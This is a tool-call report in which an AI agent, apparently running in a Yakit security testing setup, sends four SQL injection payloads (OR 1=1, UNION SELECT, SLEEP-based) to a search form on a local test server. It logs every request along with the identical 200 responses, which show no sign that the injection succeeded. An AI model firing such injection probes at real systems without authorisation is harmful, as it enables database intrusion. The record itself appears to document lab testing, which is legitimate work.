# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MuE3YFHGu8zjBOX4oTi4jrM7rY
- **Identifier**: search_sqli_hashstyle

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 4
method: GET
packet: "POST /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nsearch={{params(p)}}"
query: {}
redirect-times: 3
runtime_id: 196f5766-f044-40f7-8334-fdb09f36f98a
timeout: 10
variables:
    p:
        - '%27%20OR%201%3D1%23'
        - '%25%27%20OR%201%3D1%23'
        - '%27%20union%20select%201%2C2%2C3%2C4%2C5%2C6%23'
        - '%27%20AND%20SLEEP(3)%23'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 36,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 26\r\n\r\nsearch=%27%20OR%201%3D1%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 150,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-174453730.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    },
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 52,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 29\r\n\r\nsearch=%25%27%20OR%201%3D1%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3230342668.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    },
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 48,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 54\r\n\r\nsearch=%27%20union%20select%201%2C2%2C3%2C4%2C5%2C6%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 178,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2119559900.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    },
    {
      "artifact_error": null,
      "body_size": 340,
      "duration_ms": 43,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_search.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 30\r\n\r\nsearch=%27%20AND%20SLEEP(3)%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 154,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1604845822.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:10:56 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 340\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSearch SKU\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSearch SKU\u003c/h1\u003e\n    \u003cform method=\"post\" action=\"sku_search.php\"\u003e\n        \u003cinput type=\"text\" name=\"search\" placeholder=\"Enter SKU or Name\"\u003e\n        \u003cbutton type=\"submit\"\u003eSearch\u003c/button\u003e\n    \u003c/form\u003e\n        \u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 538,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_search.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2102718973.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=4 ===
[info] [1/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=36ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=43ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=48ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:8081/sku_search.php -> status=200, body=340 bytes, duration=52ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2102718973.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 36ms
request #1 packet (preview):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

search=%27%20OR%201%3D1%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-174453730.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:10:56 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #2 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 52ms
request #2 packet (preview):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

search=%25%27%20OR%201%3D1%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3230342668.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:10:56 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #3 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 48ms
request #3 packet (preview):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

search=%27%20union%20select%201%2C2%2C3%2C4%2C5%2C6%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2119559900.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:10:56 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #4 ---
URL: http://127.0.0.1:8081/sku_search.php
Path: /sku_search.php
HTTPS: false
Status: 200
Size: 340 bytes
Duration: 43ms
request #4 packet (preview):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

search=%27%20AND%20SLEEP(3)%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1604845822.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:10:56 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /sku_search.php | 200 | 340 | 36ms | 
2 | /sku_search.php | 200 | 340 | 52ms | 
3 | /sku_search.php | 200 | 340 | 48ms | 
4 | /sku_search.php | 200 | 340 | 43ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/33_do_http_request_search_sqli_hashstyle/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/33_do_http_request_search_sqli_hashstyle/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/33_do_http_request_search_sqli_hashstyle/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/33_do_http_request_search_sqli_hashstyle/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/33_do_http_request_search_sqli_hashstyle/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/33_do_http_request_search_sqli_hashstyle/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/33_do_http_request_search_sqli_hashstyle/manifest.json)
